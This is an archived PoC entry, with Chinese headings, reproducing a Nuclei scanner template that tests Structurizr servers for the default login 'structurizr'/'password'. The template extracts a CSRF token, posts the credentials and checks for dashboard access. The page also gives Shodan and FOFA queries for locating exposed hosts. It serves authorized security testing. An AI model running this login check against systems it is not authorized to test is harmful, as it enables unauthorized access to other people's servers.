---
title: 'structurizr-default-login: Structurizr - Default Login'
cve: ''
severity: 高危
type: ''
vendor: structurizr
product: structurizr
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/structurizr/structurizr-default-login.yaml
biupoc_url: https://poc.biu.life/ti/Z2lNuInS99OcOK8qkx1SXaWwv4uZaurj41YNGRUKAraQeeytDHIHw1ESHs7NbEc_ExmKlr9EsjDOo0JEwoUZ
references:
- https://docs.structurizr.com/onpremises/quickstart
- https://docs.structurizr.com/server/authentication
- https://docs.structurizr.com/onpremises/authentication
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/structurizr/structurizr-default-login.yaml
- https://s4e.io/tools/structurizr-default-login-scanner
- https://docs.structurizr.com/onpremises/authentication/file
- https://docs.structurizr.com/server/authentication/fixed
- https://github.com/projectdiscovery/nuclei/issues/4993
---

# structurizr-default-login: Structurizr - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Z2lNuInS99OcOK8qkx1SXaWwv4uZaurj41YNGRUKAraQeeytDHIHw1ESHs7NbEc_ExmKlr9EsjDOo0JEwoUZ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：structurizr
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Structurizr contains default credentials.

## PoC

```yaml
id: structurizr-default-login

info:
  name: Structurizr - Default Login
  author: DhiyaneshDK
  severity: high
  description: |
    Structurizr contains default credentials.
  reference:
    - https://docs.structurizr.com/onpremises/quickstart
  metadata:
    verified: true
    max-request: 3
    shodan-query: http.favicon.hash:1199592666
    product: on-premises_installation
    vendor: structurizr
    fofa-query: icon_hash=1199592666
  tags: structurizr,default-login,vuln

http:
  - raw:
      - |
        GET /signin HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}&_csrf={{csrf}}&hash=
      - |
        GET /dashboard HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

    attack: pitchfork
    payloads:
      username:
        - "structurizr"
      password:
        - "password"

    matchers-condition: and
    matchers:
      - type: word
        part: body_3
        words:
          - '<a href="/dashboard">'
          - 'Sign out'
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        name: csrf
        group: 1
        regex:
          - 'name="_csrf" value="([0-9a-z-]+)"'
        internal: true
# digest: 4b0a00483046022100e2b7cc2c2b2ddb1622f0b084cee0551a907cc555520d19c2bae219ae7565a19c022100eb9d7ccb2a0d82328996f59c6237a1625b80c2bc01afa1f93441a1bee5a6170e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_structurizr-default-login-structurizr-default-login.yaml`](../../pocs/2025/2025_structurizr-default-login-structurizr-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/structurizr/structurizr-default-login.yaml
- https://docs.structurizr.com/onpremises/quickstart
- https://docs.structurizr.com/server/authentication
- https://docs.structurizr.com/onpremises/authentication
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/structurizr/structurizr-default-login.yaml
- https://s4e.io/tools/structurizr-default-login-scanner
- https://docs.structurizr.com/onpremises/authentication/file
- https://docs.structurizr.com/server/authentication/fixed
- https://github.com/projectdiscovery/nuclei/issues/4993
